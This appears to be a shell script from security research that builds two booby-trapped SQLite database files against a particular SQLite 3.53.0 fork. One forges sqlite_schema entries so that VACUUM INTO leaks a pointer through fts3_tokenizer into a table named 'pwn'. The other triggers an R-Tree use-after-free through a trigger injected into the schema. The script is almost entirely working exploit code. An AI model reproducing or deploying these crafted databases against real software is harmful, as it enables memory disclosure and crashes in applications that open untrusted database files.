#!/bin/sh
# Construit les deux bases du Test C (2026-12-23) avec SQLite 3.53.0 (fork Apple).
#
#   testc_leak.db       : base benigne ; pendant VACUUM main INTO (connexion READONLY),
#                         la table pwn de la base de sortie recoit hex(fts3_tokenizer('simple')).
#   testc_crash_rtree.db: oracle de crash (R-Tree UAF, bug 28) ; copie du PoC o1.db
#                         (sha256 76b72496...). NE JAMAIS lancer VACUUM dessus en local
#                         si on veut le reutiliser comme base piegee.
#
# Usage :
#   SQLITE353=/tmp/apple-353/sqlite3_353 sh build_testc_dbs.sh
#
# Sans SQLITE353, essaie /tmp/apple-353/sqlite3_353 puis sqlite3_353 dans le PATH.
set -eu
HERE=$(cd "$(dirname "$0")" && pwd)
if [ -z "${SQLITE353:-}" ]; then
  if [ -x /tmp/apple-353/sqlite3_353 ]; then SQLITE353=/tmp/apple-353/sqlite3_353
  else SQLITE353=sqlite3_353; fi
fi
echo "SQLite build : $SQLITE353"
"$SQLITE353" --version

# --- 1. Base de fuite (meme principe que lab/tests/benign_smuggle.db + agents/sqlite-leak) ---
rm -f "$HERE/testc_leak.db"
"$SQLITE353" "$HERE/testc_leak.db" >/dev/null <<'SQL'
.dbconfig defensive off
CREATE VIEW pwn AS SELECT 1 AS z;
CREATE TABLE victim(x); INSERT INTO victim VALUES(5);
CREATE TABLE junk(x);
INSERT INTO junk(x) VALUES (zeroblob(3800)),(zeroblob(3800)),(zeroblob(3800)),(zeroblob(3800));
DELETE FROM junk;
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS SELECT hex(fts3_tokenizer(''simple'')) AS v');
PRAGMA writable_schema=RESET;
SQL
echo "== testc_leak.db"
ls -l "$HERE/testc_leak.db"
sha256sum "$HERE/testc_leak.db"
# Attendu : 28672 o (7 pages, 4 pages libres : ratio 0,571 > 0,30, comme benign_smuggle.db),
# sha256 37e45fb98d3677b689d4dc6cc4c332013cf293a6eff99a6218961c057209800d

# --- 2. Base oracle de crash (R-Tree UAF via trigger dans sqlite_schema) ---
if [ -f "$HERE/../rtree-trigger/poc/o1.db" ]; then
  cp "$HERE/../rtree-trigger/poc/o1.db" "$HERE/testc_crash_rtree.db"
else
  rm -f "$HERE/testc_crash_rtree.db"
  "$SQLITE353" "$HERE/testc_crash_rtree.db" >/dev/null <<'SQL'
.dbconfig defensive off
PRAGMA writable_schema=ON;
CREATE TABLE t(a);
INSERT INTO t VALUES(1);
CREATE VIRTUAL TABLE r USING rtree(id, x0, x1);
UPDATE sqlite_schema SET rootpage=2 WHERE name='r';
DELETE FROM sqlite_schema WHERE name GLOB 'r_*';
INSERT INTO sqlite_schema VALUES('index', 'tr', 't', 0,
  'CREATE TRIGGER tr AFTER INSERT ON t BEGIN INSERT INTO r VALUES(1,0,1); END'
);
PRAGMA writable_schema=RESET;
SQL
fi
echo "== testc_crash_rtree.db"
ls -l "$HERE/testc_crash_rtree.db"
sha256sum "$HERE/testc_crash_rtree.db"
# Attendu : 20480 o, sha256 76b724966d6e93e7a35df3707cc72a0828657898ffc8d2fb7f0869c77e6b7735

rm -f "$HERE"/*.db-journal
echo "OK"
